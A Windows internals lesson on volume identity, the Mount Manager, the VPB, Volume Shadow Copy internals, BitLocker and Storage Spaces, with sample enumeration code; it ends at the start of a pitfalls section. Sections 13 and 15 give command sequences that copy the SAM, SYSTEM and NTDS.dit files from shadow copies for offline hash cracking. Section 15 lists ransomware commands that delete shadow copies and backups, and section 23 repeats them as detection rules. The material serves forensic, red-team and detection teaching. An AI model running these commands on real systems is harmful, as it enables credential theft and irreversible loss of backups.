# Lesson 10 — Volumes & Volume Shadow Copy

![Volume Identity Layers & Mount Manager](assets/Lesson-10-volume-identity.svg)

![VSS Architecture & Copy-on-Write Mechanism](assets/Lesson-10-vss-architecture.svg)

---

## 1. Volumes — Three Identity Layers

**Quick Revision:** A volume is a single filesystem instance backed by a partition or virtual disk. It has three names: a drive letter (`C:`), a Volume GUID path (`\\?\Volume{GUID}\`), and a kernel device path (`\Device\HarddiskVolume3`). All three map to the same `DEVICE_OBJECT`, linked by the VPB (Volume Parameter Block).

**Deep Dive:**

| Layer | Form | Created By | Example |
|-------|------|-----------|---------|
| Drive letter | `X:` | mountmgr.sys / Disk Management / `mountvol` / `subst` | `C:` |
| Volume GUID | `\\?\Volume{GUID}\` | mountmgr.sys (persistent, survives reboots) | `\\?\Volume{a1b2c3d4-...}\` |
| Device path | `\Device\HarddiskVolumeN` | volmgr.sys (partition discovery via PnP) | `\Device\HarddiskVolume3` |

The `\Device\HarddiskVolumeN` device is created by `volmgr.sys` when it discovers a partition. PnP fires a target-device arrival notification, `mountmgr.sys` catches it, queries the volume's unique signature via `IOCTL_MOUNTDEV_QUERY_UNIQUE_ID`, checks `HKLM\SYSTEM\MountedDevices` for a previously-assigned GUID with that signature (reuses if found, allocates new otherwise), then creates the `\??\Volume{GUID}` symlink and optionally a `\??\X:` drive letter symlink.

The VPB lives on the volume's device object. Before mount, `Vpb->DeviceObject == NULL` — this is why a freshly-attached USB stick that the filesystem can't recognize still has a `\\?\Volume{GUID}\` path but every `CreateFile` returns `STATUS_UNRECOGNIZED_VOLUME`. Only at mount time does `IoVerifyVolume`/`FsRtlNotifyMount` set `Vpb->DeviceObject` to the filesystem's mounted device object and flag `VPB_MOUNTED`.

The `MountedDevices` registry blob is what makes the same external drive reappear with the same drive letter after replug — the signature-to-GUID mapping is persistent.

---

## 2. Drive Letters

**Quick Revision:** Drive letters are symlinks in the `\??\` (per-session) or `\GLOBAL??\` (system-wide) namespace, pointing to `\Device\HarddiskVolumeN`. Assignment is automatic at boot or manual via Disk Management, `mountvol`, or `subst`.

**Deep Dive:**

- **Boot:** Based on partition discovery order and `MountedDevices` registry
- **User:** Via Disk Management, `mountvol /P`, or `subst Z: C:\work`
- **Symlink:** `\??\C:` → `\Device\HarddiskVolume3`
- **Per-session:** `\??\` resolves to `\GLOBAL??\` then merges with `\Sessions\<N>\DosDevices\<LUID>\` (per-logon-session symlinks for `subst.exe` mappings)
- **`subst.exe`:** Creates short-lived per-session mappings — `subst Z: C:\work` creates `\Sessions\0\DosDevices\<LUID>\Z:` → `\Device\HarddiskVolume3\work`

A single volume can have multiple drive letters (e.g., `C:\` and `D:\` pointing to the same volume via `DefineDosDeviceW`), or no drive letter at all (junction-only mount points).

---

## 3. Mount Points

**Quick Revision:** A volume can be mounted at a directory path instead of (or in addition to) a drive letter using `SetVolumeMountPointW`. This is a proper volume mount — distinct from a junction although both use `IO_REPARSE_TAG_MOUNT_POINT`.

**Deep Dive:**

```c
// Mount volume D: at directory C:\mounted_d\
SetVolumeMountPointW(L"C:\\mounted_d\\", L"\\\\?\\Volume{...}\\");
```

- Same effect as `mklink /J` but creates a proper volume mount registered with the Mount Manager
- The target directory must be empty and on an NTFS volume
- `DeleteVolumeMountPointW` removes the mount
- Enumerate junction mount points on a volume: `FindFirstVolumeMountPointW` / `FindNextVolumeMountPointW`
- Mount points are how the OS handles volumes without drive letters — EFI System Partition, Recovery partition, etc. are mounted on-demand without letters

---

## 4. Volume Enumeration

**Quick Revision:** `FindFirstVolumeW`/`FindNextVolumeW` enumerate every mounted volume by `\\?\Volume{GUID}\` form; `GetVolumePathNamesForVolumeNameW` maps each GUID to its mount points. This is more reliable than `GetLogicalDrives` because volumes can exist without drive letters.

**Deep Dive:**

```c
WCHAR vol[MAX_PATH];
HANDLE h = FindFirstVolumeW(vol, MAX_PATH);  // returns \\?\Volume{GUID}\
do {
    WCHAR paths[1024]; DWORD ret;
    // Map GUID → all mount strings (drive letters + directory junctions)
    GetVolumePathNamesForVolumeNameW(vol, paths, sizeof(paths)/2, &ret);
    // paths is multi-string (double NULL terminated)
    // Each entry = a mount point for this volume
} while (FindNextVolumeW(h, vol, MAX_PATH));
FindVolumeClose(h);
```

A typical Windows system has more volumes than drive letters: EFI System Partition, Microsoft Reserved Partition, and Windows Recovery Environment partition all appear as `\\?\Volume{GUID}\` entries with no mount points — they're mounted only when the OS needs them.

---

## 5. Volume APIs Full Table

**Quick Revision:** Complete API surface for volume management — enumeration, information, mount control, and DOS device manipulation.

**Deep Dive:**

| API | Purpose |
|-----|---------|
| `GetLogicalDrives` | Bitmap of drive letters in use |
| `GetLogicalDriveStringsW` | Strings of drive roots (`"C:\\"`) |
| `FindFirstVolumeW` / `FindNextVolumeW` / `FindVolumeClose` | Enumerate `\\?\Volume{GUID}` |
| `GetVolumeNameForVolumeMountPointW` | Drive letter / mount point → GUID |
| `GetVolumePathNameW` | Path → containing volume root |
| `GetVolumePathNamesForVolumeNameW` | GUID → all mount strings |
| `GetVolumeInformationW` | FS type, label, serial, flags |
| `GetDiskFreeSpaceExW` | Free/total bytes |
| `SetVolumeMountPointW` / `DeleteVolumeMountPointW` | Add/remove directory mount |
| `QueryDosDeviceW` | Resolve `\??\X:` to `\Device\...` |
| `DefineDosDeviceW` | Create/remove drive letter symlink |
| `GetDriveTypeW` | `DRIVE_FIXED` / `_REMOVABLE` / `_REMOTE` / `_CDROM` / `_RAMDISK` |
| `FindFirstVolumeMountPointW` | Enumerate junction mount points on a volume |

---

## 6. VPB — Volume Parameter Block

**Quick Revision:** The `_VPB` structure lives on the volume's device object and connects the raw partition device (created by `volmgr.sys`) to the filesystem's mounted device object. Before mount, `Vpb->DeviceObject` is NULL; after mount, it points to the FS volume DO.

**Deep Dive:**

```c
typedef struct _VPB {
    CSHORT  Type;                // IO_TYPE_VPB (0x0A)
    CSHORT  Size;                // sizeof(_VPB), typically 0x60
    USHORT  Flags;               // VPB_MOUNTED, VPB_LOCKED, VPB_PERSISTENT, VPB_RAW_MOUNT
    USHORT  VolumeLabelLength;   // bytes
    struct _DEVICE_OBJECT* DeviceObject;   // file system's mounted volume DO (NULL before mount)
    struct _DEVICE_OBJECT* RealDevice;     // storage stack's partition DO (volmgr.sys)
    ULONG   SerialNumber;
    ULONG   ReferenceCount;
    WCHAR   VolumeLabel[MAXIMUM_VOLUME_LABEL_LENGTH / sizeof(WCHAR)];  // 32 WCHARs
} VPB, *PVPB;
```

**VPB Flags:**
- `VPB_MOUNTED` (0x0001) — Filesystem has mounted this volume
- `VPB_LOCKED` (0x0002) — Volume is locked (exclusive access)
- `VPB_PERSISTENT` (0x0004) — Persistent mount
- `VPB_RAW_MOUNT` (0x0008) — Raw filesystem mount (no real FS recognized)

**Mount sequence:**
1. `volmgr.sys` creates partition `DEVICE_OBJECT` with uninitialized VPB
2. Filesystem recognizer sends volume to the appropriate FS driver
3. FS driver calls `IoVerifyVolume` / `FsRtlNotifyMount`
4. FS allocates its own volume `DEVICE_OBJECT` (Volume Control Block)
5. `Vpb->DeviceObject` set to FS volume DO, `VPB_MOUNTED` flag set
6. Now IRPs for `\\?\Volume{GUID}\foo` pass through the FS

Before mount: `Vpb->Flags & VPB_MOUNTED == 0`, `Vpb->DeviceObject == NULL` → any `CreateFile` returns `STATUS_UNRECOGNIZED_VOLUME`.

---

## 7. DEVICE_OBJECT Relevant Fields

**Quick Revision:** The `_DEVICE_OBJECT` structure represents a device in the kernel. For volume devices, the key field is `Vpb` which links to the VPB, and `AttachedDevice` which points to the next-higher device in the filter stack.

**Deep Dive:**

```c
typedef struct _DEVICE_OBJECT {
    CSHORT       Type;
    USHORT       Size;
    LONG         ReferenceCount;
    PDRIVER_OBJECT DriverObject;
    PDEVICE_OBJECT NextDevice;
    PDEVICE_OBJECT AttachedDevice;     // device above me in the stack (filter chain)
    PIRP         CurrentIrp;
    PIO_TIMER    Timer;
    ULONG        Flags;                // DO_VERIFY_VOLUME, DO_DIRECT_IO, DO_BUFFERED_IO
    ULONG        Characteristics;      // FILE_REMOVABLE_MEDIA, FILE_AUTOGENERATED_DEVICE_NAME
    PVPB         Vpb;                  // Volume Parameter Block (FS-mountable devices only)
    PVOID        DeviceExtension;      // driver-private context
    ULONG        DeviceType;           // FILE_DEVICE_DISK, _CD_ROM, _VIRTUAL_DISK, ...
    CCHAR        StackSize;            // # of stack locations needed for IRPs
    ULONG        AlignmentRequirement;
    KDEVICE_QUEUE DeviceQueue;
    KDPC         Dpc;
    ULONG        ActiveThreadCount;
    PSECURITY_DESCRIPTOR SecurityDescriptor;
    KEVENT       DeviceLock;
    USHORT       SectorSize;           // physical sector size (512, 4096, etc.)
} DEVICE_OBJECT, *PDEVICE_OBJECT;
```

The volume device stack (from top to bottom):
1. NTFS/ReFS volume device object (FS)
2. Filter drivers (`volsnap.sys`, `fvevol.sys`, etc.) via `AttachedDevice` chain
3. Partition device object (raw, created by `volmgr.sys`)

---

## 8. Mount Manager (mountmgr.sys)

**Quick Revision:** `mountmgr.sys` handles the GUID-to-letter mapping for all volumes. It receives PnP notifications, queries unique IDs, persists mappings in the registry, and creates symlinks in the object namespace.

**Deep Dive:**

**Mount Manager workflow:**
1. Receives PnP target-device arrival notification
2. Sends `IOCTL_MOUNTDEV_QUERY_UNIQUE_ID` to extract the volume's unique signature (disk signature + partition offset, or GPT partition GUID)
3. Checks `HKLM\SYSTEM\MountedDevices` for a previously-assigned GUID with that signature — reuses if found
4. Otherwise allocates a new GUID and records it in `MountedDevices` with the signature as the value name
5. Creates `\??\Volume{GUID}\` symbolic link → `\Device\HarddiskVolumeN`
6. For drive letters: consults per-machine auto-mount policy (`IOCTL_MOUNTMGR_SET_AUTO_MOUNT`); if allowed, picks next available letter and creates `\??\X:` → `\Device\HarddiskVolumeN`

**Namespace resolution chain:**
- `\??\` is per-session — resolves to `\GLOBAL??\` first
- Then merges with `\Sessions\<N>\DosDevices\<LUID>\` (per-logon-session, for `subst.exe` mappings)
- `\GLOBAL??\` contains persistent system-wide entries

**Why EFI/recovery partitions don't get letters:** The Mount Manager honors `IOCTL_MOUNTMGR_KEEP_LINKS_WHEN_OFFLINE` policy and `NoAutoMount` for system-reserved partitions. They're still discoverable via `FindFirstVolumeW` but skipped in Explorer.

---

## 9. Namespace Shapes

**Quick Revision:** Windows has multiple path forms for volumes. Choosing the right form matters for forensic tools, setup utilities, and user-facing applications.

**Deep Dive:**

| Form | Example | Notes |
|------|---------|-------|
| Drive letter root | `C:\` | DOS namespace, requires mapped letter |
| Drive letter device | `\\.\C:` | Raw volume, no FS parsing (admin!) |
| Drive letter FS root | `\\.\C:\` | Volume root directory via FS |
| Volume GUID | `\\?\Volume{...}\` | Stable, works without letter |
| Long-path prefix | `\\?\C:\very\long\path...` | Bypasses MAX_PATH (32K limit) |
| NT namespace | `\Device\HarddiskVolume3` | Kernel form, not for Win32 APIs |
| GLOBALROOT | `\\?\GLOBALROOT\Device\...` | Win32 → kernel namespace bridge |
| UNC | `\\server\share\path` | Network path |
| Pipe | `\\.\pipe\name` | Named pipe (`\Device\NamedPipe`) |
| Mailslot | `\\.\mailslot\name` | Mailslot |

**Critical distinction:** `\\.\C:` (no trailing slash) opens the **raw volume device** — `ReadFile` reads raw sectors, requires admin. `\\.\C:\` (with trailing slash) opens the **volume root directory** through the filesystem. Off-by-one slash, completely different semantics.

**Forensic tool guidance:**
- Always operate on `\\?\Volume{GUID}` to be drive-letter-agnostic
- Use `\\.\PhysicalDriveN` for below-volume-layer operations (disk imaging)
- User-facing tools use `C:\`

---

## 10. VSS — Volume Shadow Copy Service

**Quick Revision:** VSS (Win XP+) creates point-in-time snapshots of volumes using block-level copy-on-write. Used by System Restore, Windows Backup, Previous Versions, and VSS-aware backup software (Veeam, etc.). The snapshot is nearly instantaneous — it grows only as the live volume diverges.

**Deep Dive:**

### Four-Layer Architecture

1. **VSS Requestor** — Backup software that requests a snapshot (Veeam, `wbadmin`, `vshadow.exe`)
2. **VSS Service (`vssvc.exe`)** — User-mode COM coordinator. Implements `IVssBackupComponents`. Manages writer/provider/requestor handshake.
3. **VSS Writers** — Application services (SQL Server, Exchange, Hyper-V, Active Directory, IIS Metabase, plus 30+ others) that implement `IVssWriterCallback`. On `OnFreeze`, they flush dirty state and quiesce I/O; on `OnThaw`, resume.
4. **VSS Provider** — At least one. Microsoft Software Shadow Copy Provider (`{b5946137-7b9f-4925-af80-51abd60b20d5}`) uses `volsnap.sys` for copy-on-write at the volume layer. Hardware providers (NetApp, EMC) exist for SAN-backed snapshots.

---

## 11. volsnap.sys — Copy-on-Write Engine

**Quick Revision:** `volsnap.sys` is a volume filter driver (altitude ~180400, System Recovery class) that sits between the filesystem and the volume manager. It intercepts every block write to a volume that has at least one active shadow and performs copy-on-write to preserve pre-snapshot block contents.

**Deep Dive:**

**Copy-on-Write mechanism:**
1. `IRP_MJ_WRITE` arrives at `volsnap.sys` for a block on a volume with active shadows
2. `volsnap` checks its **differential bitmap** — has this block been preserved yet?
3. If **not preserved** (first write since snapshot):
   a. Issue synchronous read of the **old block contents**
   b. Write old data to the **shadow storage area** (hidden sparse file under `System Volume Information\{GUID}`, reserved by `vssadmin add shadowstorage`)
   c. Record the mapping in the differential bitmap
4. Let the write proceed to the live volume

**Reading from a shadow** (`\\?\GLOBALROOT\Device\HarddiskVolumeShadowCopyN\`):
- **Untouched blocks** → read from the live volume (same data as at snapshot time)
- **Modified blocks** → read from the diff area (old data preserved by COW)

This is why a snapshot exists in milliseconds and grows only as the live volume diverges — and why `vssadmin delete shadows` (ransomware's favorite) is destructive and irreversible.

**Shadow storage:**
- Allocation: `vssadmin add shadowstorage /for=C: /on=D: /maxsize=10%`
- `maxsize` is a hard cap; when full, older shadows are deleted automatically (LRU)
- Hard limit: 64 shadow copies per volume

---

## 12. VSS COM Workflow

**Quick Revision:** Programmatic snapshot creation uses the COM `IVssBackupComponents` interface — gather writer metadata, start a snapshot set, add volumes, prepare, execute, then query the snapshot device path.

**Deep Dive:**

```c
IVssBackupComponents* bc;
CoCreateInstance(CLSID_VSSBackupComponents, NULL, CLSCTX_LOCAL_SERVER,
    IID_IVssBackupComponents, (void**)&bc);
bc->InitializeForBackup();
bc->SetBackupState(TRUE, FALSE, VSS_BT_FULL, FALSE);

// Collect writer metadata (SQL, Exchange, Hyper-V, AD, etc.)
IVssAsync* async;
bc->GatherWriterMetadata(&async);
async->Wait(); async->Release();

// Start snapshot set and add volume
VSS_ID snapshotSet;
bc->StartSnapshotSet(&snapshotSet);

VSS_ID snapId;
bc->AddToSnapshotSet(L"C:\\", GUID_NULL, &snapId);

// Writers freeze (flush + quiesce I/O)
bc->PrepareForBackup(&async); async->Wait(); async->Release();

// volsnap.sys starts COW — snapshot is now live!
bc->DoSnapshotSet(&async);    async->Wait(); async->Release();

// Query the snapshot's device path
VSS_SNAPSHOT_PROP prop;
bc->GetSnapshotProperties(snapId, &prop);
// prop.m_pwszSnapshotDeviceObject =
//   \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy23
```

The `m_pwszSnapshotDeviceObject` path is what you `CreateFileW` against. The shadow exists until the program calls `Release()` on the `IVssBackupComponents` (or `DeleteSnapshotSet`).

---

## 13. Accessing Snapshots

**Quick Revision:** A shadow appears as `\\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy<N>\`. Treat it as a separate volume. This is the classic technique for reading locked files — live SAM/SYSTEM hives are locked, but the shadow copy is open.

**Deep Dive:**

```c
// Read SAM hive from shadow copy — live file is locked by SYSTEM
HANDLE h = CreateFileW(
    L"\\\\?\\GLOBALROOT\\Device\\HarddiskVolumeShadowCopy1"
    L"\\Windows\\System32\\config\\SAM",
    GENERIC_READ,
    0,          // no sharing needed — shadow is read-only
    NULL,
    OPEN_EXISTING,
    FILE_FLAG_BACKUP_SEMANTICS,  // required for directory traversal
    NULL);
// ReadFile to extract hive contents
```

**Command-line access:**
```cmd
:: Create shadow
vssadmin create shadow /for=C:

:: List shadows — get the Shadow Copy Volume name
vssadmin list shadows

:: Access shadow (note: needs elevated cmd, and the symlink form)
mklink /D C:\shadow \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\
dir C:\shadow\Windows\System32\config\
```

---

## 14. VSS Internals — Writer Registry & State

**Quick Revision:** VSS writers register under `HKLM\SYSTEM\CurrentControlSet\Services\VSS\Settings`. `vssadmin list writers` queries each registered writer via COM and collects status: Stable, Waiting for completion, or Failed.

**Deep Dive:**

**Writer states:**
- **Stable** — Idle, ready for next snapshot
- **Waiting for completion** — Currently in snapshot cycle
- **Failed** — Last operation errored (visible via `LastError`)

Failed writers (commonly Exchange, SQL, or SharePoint VSS Writer) cause backup software to fall back to **crash-consistent snapshots** — which work but may require log replay on restore.

**ETW Providers for VSS:**

| Provider GUID | Name |
|---------------|------|
| `{67FE2216-727A-40CB-94B2-C02211EDB34A}` | Microsoft-Windows-VolumeSnapshot-Driver |
| `{9138500E-3648-4EDB-AA4C-859E9F7B7C38}` | Microsoft-Windows-VSS |
| `{F818EBB3-FBC4-46B7-9C46-3760CE2BD7C3}` | Microsoft-Windows-VSS-Tracing |

**Forensics:** `wevtutil qe Microsoft-Windows-VSS/Operational` shows every shadow creation, deletion, and mount. Critical for incident response — ransomware shadow deletion is logged here even when the host event log was tampered with (provided centralized forwarding is configured).

---

## 15. Forensic / Red Team Relevance

**Quick Revision:** VSS shadows preserve historical file contents. Forensics recovers deleted data from old snapshots. Red teams use shadows to extract locked credential stores. Ransomware deletes shadows to prevent recovery.

**Deep Dive:**

### Credential Extraction via Shadow

**SAM/SYSTEM hive extraction (local hashes):**
```cmd
vssadmin create shadow /for=C:
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\System32\config\SAM C:\temp\
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\System32\config\SYSTEM C:\temp\
:: Now crack offline with secretsdump.py / mimikatz
```

**NTDS.dit extraction (Domain Controller — Active Directory credential database):**
```cmd
vssadmin create shadow /for=C:
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\NTDS\ntds.dit C:\temp\
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\System32\config\SYSTEM C:\temp\
:: secretsdump.py -ntds ntds.dit -system SYSTEM LOCAL
```

### Ransomware Shadow Deletion

Near-universal ransomware step:
```cmd
vssadmin delete shadows /all /quiet
wmic shadowcopy delete
wbadmin delete catalog -quiet
bcdedit /set {default} recoveryenabled No
```

### Forensic Timeline from Shadows

Historical file contents can be recovered for files that existed at the moment of each snapshot. Forensics tools (Volatility, Eric Zimmerman's VSCMount) mount each shadow for offline analysis. Shadows are the basis for the "Previous Versions" UI.

---

## 16. Storage Spaces

**Quick Revision:** Storage Spaces (Win 8+) provides software RAID — pools physical disks and creates virtual disks with redundancy. Drivers: `spaceport.sys` (port driver), `clusport.sys` (pool driver), `spacecontrol.sys` (management). Uses ReFS for integrity stream benefits.

**Deep Dive:**

- **Pool:** A set of physical disks grouped together
- **Space (virtual disk):** Carved from a pool with redundancy policy:
  - **Simple** — RAID0-like (striping, no redundancy)
  - **Mirror** — RAID1/10 (2-way or 3-way mirror)
  - **Parity** — RAID5/6 (single or dual parity)
- Each space is a `\Device\HarddiskN` with its own VPB — from NTFS's perspective it's just another volume
- **ReFS + Integrity Streams:** Per-block checksum lets Storage Spaces auto-heal a bit-rotted block from a mirror copy
- **Storage Spaces Direct (S2D):** Extends across cluster nodes for hyperconverged scenarios; uses `csvfs.sys` for cluster shared volumes

---

## 17. BitLocker Drive Encryption

**Quick Revision:** BitLocker provides volume-level encryption via `fvevol.sys`, a volume filter driver that attaches below NTFS. It transparently AES-encrypts/decrypts each block on the way to/from disk. Key material is released by TPM at boot.

**Deep Dive:**

**Key material flow at boot:**
1. TPM measures boot components; if PCR values match policy, releases the **Volume Master Key (VMK)** to `winload.exe`/`winresume.exe`
2. VMK decrypts the **Full Volume Encryption Key (FVEK)** stored in the volume's BitLocker metadata
3. `fvevol.sys` initializes with the FVEK; all subsequent I/O is transparently encrypted/decrypted

**BitLocker metadata:** Stored in three redundant copies on the volume. Fields include algorithm (AES-CBC vs AES-XTS, 128/256-bit), recovery key escrow, fingerprints. `manage-bde -status` queries this.

**VSS interaction:** `volsnap.sys` sits **above** `fvevol.sys` in the storage stack. Snapshots store **ciphertext blocks**. Mounting the shadow through `\\?\GLOBALROOT\...\HarddiskVolumeShadowCopyN` still goes through `fvevol.sys`, so reads return plaintext — the encryption layer is below the snapshot layer. The FVEK is per-volume; copying ciphertext blocks to an unencrypted backup target requires explicit decryption via the VSS unlock path.

---

## 18. Volume Filter Stack Ordering

**Quick Revision:** Multiple filter drivers attach to the volume device stack between the filesystem and the raw partition device. Their ordering matters for correctness.

**Deep Dive:**

| Driver | Role | Stack Position |
|--------|------|---------------|
| `volsnap.sys` | VSS copy-on-write | Above `fvevol` — snapshots ciphertext |
| `fvevol.sys` | BitLocker encryption | Above partition, below `volsnap` |
| `rdyboost.sys` | ReadyBoost USB cache | Attaches to removable media |
| `wof.sys` | Windows Overlay Filter (CompactOS) | Install-time compression |
| `dax.sys` | Storage-class memory (DAX) | Direct access (bypass cache) |
| `vmms.sys` companion | Hyper-V VHD attach | Virtual disk presentation |

**Order matters:** `volsnap` must be above `fvevol` to snapshot encrypted volumes correctly — snapshot stores ciphertext, `fvevol` decrypts on read. If reversed, snapshots would store plaintext, leaking data.

---

## 19. ReadyBoost

**Quick Revision:** `rdyboost.sys` (Vista+) treats a USB flash drive as an L4 cache for the page file. Mostly obsolete with SSDs. Uses a hidden `ReadyBoost.sfcache` file on the USB device.

**Deep Dive:**

- Attaches as a volume filter on removable media
- Uses the USB device for spillover paging — the page file remains on the system disk
- Creates `ReadyBoost.sfcache` (hidden, encrypted) on the USB drive
- Skip ReadyBoost devices in backup tools — the sfcache file has special `volsnap` behavior

---

## 20. Code — enum-volumes.cpp

Enumerates every mounted volume, resolves its kernel device path, filesystem type, label, and all mount points.

```cpp
// cl /EHsc /W4 enum-volumes.cpp
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <cstdio>

int main(void) {
    wchar_t vol[MAX_PATH];
    // FindFirstVolumeW returns \\?\Volume{GUID}\ for each mounted volume
    HANDLE find = FindFirstVolumeW(vol, MAX_PATH);
    if (find == INVALID_HANDLE_VALUE) {
        fprintf(stderr, "FindFirstVolume: %lu\n", GetLastError());
        return 1;
    }

    do {
        wprintf(L"Volume: %s\n", vol);

        // Strip trailing backslash for QueryDosDevice (it wants bare name)
        size_t len = wcslen(vol);
        wchar_t devname[1024] = {};
        if (len > 5 && vol[len-1] == L'\\') vol[len-1] = 0;
        // Skip leading "\\?\" prefix — QueryDosDeviceW expects DOS device name
        if (QueryDosDeviceW(vol + 4, devname, 1024))
            wprintf(L"  Device: %s\n", devname);  // \Device\HarddiskVolumeN
        if (len > 5) vol[len-1] = L'\\';  // restore trailing backslash

        // Filesystem type + label (fails for unmounted/no-media volumes)
        wchar_t fsname[MAX_PATH] = {}, label[MAX_PATH] = {};
        DWORD serial = 0, mc = 0, flags = 0;
        if (GetVolumeInformationW(vol, label, MAX_PATH,
                &serial, &mc, &flags, fsname, MAX_PATH))
            wprintf(L"  FS: %s  Label: \"%s\"  Serial: %08lX\n",
                fsname, label, serial);

        // All mount points — drive letters + directory junctions
        wchar_t paths[2048] = {};
        DWORD ret = 0;
        if (GetVolumePathNamesForVolumeNameW(vol, paths,
                sizeof(paths)/sizeof(wchar_t), &ret)) {
            if (!paths[0]) {
                wprintf(L"  (no mount points)\n");  // EFI, Recovery, etc.
            } else {
                // Multi-string: walk until double NULL
                for (wchar_t* p = paths; *p; p += wcslen(p) + 1)
                    wprintf(L"  Mount: %s\n", p);
            }
        }
        wprintf(L"\n");
    } while (FindNextVolumeW(find, vol, MAX_PATH));

    FindVolumeClose(find);
    return 0;
}
```

---

## 21. Code — volume-storage-info.cpp

Queries the `STORAGE_DEVICE_NUMBER` and `STORAGE_ACCESS_ALIGNMENT_DESCRIPTOR` for a volume — reveals physical/logical sector sizes, bus type, and product ID. Useful for determining 4Kn vs 512e drives and forensic device identification.

```cpp
// cl /EHsc /W4 volume-storage-info.cpp
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <winioctl.h>
#include <cstdio>

int wmain(int argc, wchar_t** argv) {
    // Default to \\.\C: — opens raw volume device (needs admin)
    const wchar_t* root = (argc >= 2) ? argv[1] : L"\\\\.\\C:";

    HANDLE h = CreateFileW(root, 0,
        FILE_SHARE_READ | FILE_SHARE_WRITE, NULL, OPEN_EXISTING, 0, NULL);
    if (h == INVALID_HANDLE_VALUE) {
        fprintf(stderr, "CreateFile %S: %lu (admin required)\n", root, GetLastError());
        return 1;
    }

    // Query device number — maps volume to PhysicalDriveN
    STORAGE_DEVICE_NUMBER sdn{};
    DWORD ret = 0;
    if (DeviceIoControl(h, IOCTL_STORAGE_GET_DEVICE_NUMBER,
            NULL, 0, &sdn, sizeof(sdn), &ret, NULL)) {
        printf("DeviceType        : 0x%lX\n", sdn.DeviceType);
        printf("DeviceNumber      : %lu  (i.e. \\\\.\\PhysicalDrive%lu)\n",
            sdn.DeviceNumber, sdn.DeviceNumber);
        printf("PartitionNumber   : %ld\n", sdn.PartitionNumber);
    }

    // Query alignment — logical vs physical sector size
    STORAGE_PROPERTY_QUERY q{};
    q.PropertyId = StorageAccessAlignmentProperty;
    q.QueryType  = PropertyStandardQuery;

    STORAGE_ACCESS_ALIGNMENT_DESCRIPTOR a{};
    if (DeviceIoControl(h, IOCTL_STORAGE_QUERY_PROPERTY,
            &q, sizeof(q), &a, sizeof(a), &ret, NULL)) {
        printf("BytesPerLogical   : %lu\n", a.BytesPerLogicalSector);   // 512 for 512e
        printf("BytesPerPhysical  : %lu\n", a.BytesPerPhysicalSector);  // 4096 for 4Kn
        printf("BytesPerCacheLine : %lu\n", a.BytesPerCacheLine);
        printf("OffsetForSectorAl : %lu\n", a.BytesOffsetForSectorAlignment);
    }

    // Query device descriptor — bus type, product, serial
    STORAGE_PROPERTY_QUERY q2{};
    q2.PropertyId = StorageDeviceProperty;
    q2.QueryType  = PropertyStandardQuery;
    BYTE descBuf[1024]{};
    if (DeviceIoControl(h, IOCTL_STORAGE_QUERY_PROPERTY,
            &q2, sizeof(q2), descBuf, sizeof(descBuf), &ret, NULL)) {
        auto* d = (STORAGE_DEVICE_DESCRIPTOR*)descBuf;
        printf("BusType           : %u\n", d->BusType);
        // BusTypeNvme=17, BusTypeSata=11, BusTypeUsb=7
        if (d->ProductIdOffset)
            printf("Product           : %s\n", (char*)descBuf + d->ProductIdOffset);
        if (d->SerialNumberOffset)
            printf("Serial            : %s\n", (char*)descBuf + d->SerialNumberOffset);
        // Serial is what Mount Manager uses for device recognition
    }

    CloseHandle(h);
    return 0;
}
```

**Key observations when running:**
- Modern NVMe SSD: `BytesPerLogicalSector` = 512 (512e compat), `BytesPerPhysicalSector` = 4096. Doing 512-byte aligned `FILE_FLAG_NO_BUFFERING` writes works but each is a read-modify-write at hardware level — performance halves.
- `BusType` decodes to NVMe=17, SATA=11, USB=7 — useful for forensic tools to distinguish attached devices.
- The `STORAGE_DEVICE_DESCRIPTOR` serial number is what the Mount Manager uses (along with disk signature) to recognize the same device across reboots.

---

## 22. Inspection Commands

**Quick Revision:** Built-in tools for volume management and VSS inspection from the command line, PowerShell, and WinDbg.

**Deep Dive:**

### Command Line

```cmd
:: Disk partitioning (interactive)
diskpart

:: List volumes + mount points
mountvol

:: All drives
fsutil fsinfo drives

:: Free space
fsutil volume diskfree C:

:: VSS shadows
vssadmin list shadows
vssadmin list writers
vssadmin list shadowstorage
```

### WinDbg / kd

```
0: kd> !devnode 0 1
    ; Walk entire device tree — find HarddiskVolume devices

0: kd> !volume <addr>
    ; Display volume structure details

0: kd> dt nt!_VPB <address>
    +0x000 Type             : 0x0a
    +0x002 Size             : 0x60
    +0x004 Flags            : 1 (VPB_MOUNTED)
    +0x008 DeviceObject     : 0xffffe00x`xxxxxxxx  ; FS volume DO
    +0x010 RealDevice       : 0xffffe00x`yyyyyyyy  ; partition DO

0: kd> dt nt!_DEVICE_OBJECT <address> Vpb AttachedDevice DriverObject StackSize
    ; Quick view of device stack relationships

0: kd> !object \GLOBAL??\C:
    ; Shows symlink: C: → \Device\HarddiskVolume3

0: kd> !object \GLOBAL??\Volume{...}
    ; Shows GUID symlink → \Device\HarddiskVolumeN
```

---

## 23. Detection / EDR Angle

**Quick Revision:** VSS shadow deletion is a near-universal ransomware step. Shadow creation followed by credential file access is textbook hash extraction. `DefineDosDevice` with unusual targets enables path confusion attacks.

**Deep Dive:**

### High-Fidelity Detection Rules

1. **`vssadmin delete shadows /all /quiet`** in Sysmon Event 1 command line — near-universal ransomware indicator
2. **`wmic shadowcopy delete`** — alternate ransomware deletion method
3. **`bcdedit /set {default} recoveryenabled No`** — disabling System Recovery
4. **`wbadmin delete catalog`** — deleting backup catalog
5. **Shadow creation + SAM/SYSTEM/NTDS.dit access** from same process — credential extraction via VSS

### Suspicious Activity

6. **`DefineDosDeviceW` with unusual targets** (e.g., remapping `Z:` to `\Device\NamedPipe\...`) — path confusion attack. Requires admin since Win 10.
7. **`subst` usage combined with elevation** — benign but rare, monitor combinations
8. **Volume Shadow Copy Service ETW** — `{67FE2216-727A-40CB-94B2-C02211EDB34A}` emits creation/deletion events
9. **NTDS.dit access on Domain Controllers** via shadow path — credential-dumping crown jewel; track all shadow operations on DC volumes

---

## 24. Pitfalls

**Quick Revision:** Seven common pitfalls when working with volumes and VSS.

**Deep Dive:**

### 1. Comparing Drive Letters by String

